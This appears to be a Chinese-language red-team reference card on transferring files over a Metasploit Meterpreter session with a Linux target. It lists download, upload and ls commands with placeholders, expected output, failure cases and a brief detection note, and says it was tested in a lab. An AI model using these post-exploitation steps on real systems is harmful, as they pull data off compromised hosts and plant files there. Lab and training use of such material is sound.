# Meterpreter 文件传输（R-MSF-15）

- 服务：Meterpreter 会话（Linux 目标） ｜ 端口：— ｜ 动作：在目标与本机之间下载/上传文件并核对落盘 ｜ 工具：`msfconsole`（`sessions`、`download`、`upload`、`ls`） ｜ 适用系统与版本：Linux 目标；Metasploit Framework 6.5.x（核对版本 6.5.7-dev） ｜ 前提：Meterpreter 会话；本地路径在**运行 msfconsole 的那台主机上**必须存在 ｜ 占位符：`<SESSION_ID>`、`<LOCAL_PATH>`、`<REMOTE_PATH>` ｜ 证据状态：靶场实测

## download 与 upload

`sessions -i <SESSION_ID> -C "download <REMOTE_PATH> <LOCAL_PATH>"`
条件：Meterpreter 会话；`<REMOTE_PATH>` 按目标视角填写，`<LOCAL_PATH>` 为运行 msfconsole 主机上的落盘路径或目录。
作用：`download` 从目标取文件到本机；本地参数给目录时按远端原名存入该目录，给全路径更可预期。
`sessions -i <SESSION_ID> -C "upload <LOCAL_PATH> <REMOTE_PATH>"`
条件：Meterpreter 会话；`<LOCAL_PATH>` 必须在运行 msfconsole 的主机上真实存在，`<REMOTE_PATH>` 为目标可写路径。
作用：`upload` 把本机文件传到目标；两端都给全路径更可预期。
`sessions -i <SESSION_ID> -C "ls -l <REMOTE_PATH>"`
条件：上传后核对目标文件是否落盘、大小是否与本地一致时使用。
作用：`ls -l` 查看目标文件的权限、大小与时间。

## 预期输出与失败分支

- 下载成功：`[*] Completed  : <REMOTE_PATH> -> <LOCAL_PATH>`；若本地参数给的是目录，实际按远端原名落进该目录。
- 上传成功：`[*] Uploading  : <LOCAL_PATH> -> <REMOTE_PATH>` 与 `[*] Completed  : ...`；随后 `ls -l` 输出中文件大小与本地一致说明传输完整。
- `No such file or directory @ rb_file_s_stat - <path>`：本地路径不存在或路径映射错（如在 WSL/容器内把 `/tmp/...` 当成了项目文件所在路径），先在本机 `ls <path>` 确认。
- `Error: Operation failed: 1` 一类：目标路径不可写或无权限，换目录。
- 路径视角：本地路径按运行 msfconsole 的主机解析；WSL/容器中注意子系统文件系统与宿主机路径映射，本地路径换成真实存在路径即可。

## 对应检测观测

- 文件读取/写入的系统调用，以及下载文件的落盘位置与大小。

## 来源与许可

- Metasploit Framework 6.5.x 靶场实测（核对版本 6.5.7-dev）；许可 BSD。
